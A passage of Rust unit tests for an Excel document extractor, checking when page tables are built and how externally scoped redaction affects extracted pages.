        assert!(pages[0].content.contains("Hello"), "{:?}", pages[0].content);
    }

    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_path_extraction_builds_page_tables_only_when_pages_are_requested() {
        let file = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(file.path(), build_test_xlsx(&[])).unwrap();
        let requested = ExtractionConfig {
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..Default::default()
        };

        for (config, page_tables) in [(ExtractionConfig::default(), 0), (requested, 1)] {
            let doc = ExcelExtractor::new()
                .extract_path(file.path(), XLSX_MIME, &config)
                .await
                .unwrap();

            assert_eq!(doc.tables.len(), 1);
            assert_eq!(
                doc.prebuilt_pages.unwrap()[0].tables.len(),
                page_tables,
                "path site built the wrong page tables"
            );
        }
    }

    #[cfg(all(feature = "excel", feature = "redaction", feature = "tokio-runtime"))]
    #[tokio::test]
    async fn test_externally_scoped_redaction_keeps_page_tables_without_redaction_config() {
        use crate::core::config::RedactionOffsetEncoding;
        use crate::text::redaction::external::{ExternalRedactionRequest, scope_external_redaction};

        let data = build_test_xlsx(&[]);
        let config = ExtractionConfig::default();
        assert!(config.redaction.is_none());
        let request = ExternalRedactionRequest::new(Vec::new(), RedactionOffsetEncoding::UnicodeCodePoints, 1, false);

        let scoped = scope_external_redaction(request, async {
            ExcelExtractor::new()
                .extract_content(&data, XLSX_MIME, &config)
                .await
                .unwrap()
        })
        .await;
        let unscoped = ExcelExtractor::new()
            .extract_content(&data, XLSX_MIME, &config)
            .await
            .unwrap();

        assert_eq!(scoped.prebuilt_pages.unwrap()[0].tables.len(), 1);
        assert_eq!(unscoped.prebuilt_pages.unwrap()[0].tables.len(), 0);
    }
}
